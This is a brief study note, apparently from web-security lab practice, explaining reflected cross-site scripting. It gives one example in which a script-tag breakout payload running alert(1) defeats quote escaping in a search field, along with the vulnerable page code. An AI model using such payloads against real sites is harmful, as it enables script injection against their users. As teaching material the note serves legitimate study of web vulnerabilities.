# XSS

## Reflected
Means that `JS` code that is send to server and sent back to be executed in the client.

### Example 1
Search `input` where `'` is escaped `/'`
```html
</script><script>alert(1)</script>
```
If inserted inside `HTML` body:
```html
<script>
    var searchTerms = '</script><script>alert(1)</script>'; // Causes a syntax error
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
</script>
```
It triggers `alert(1)`
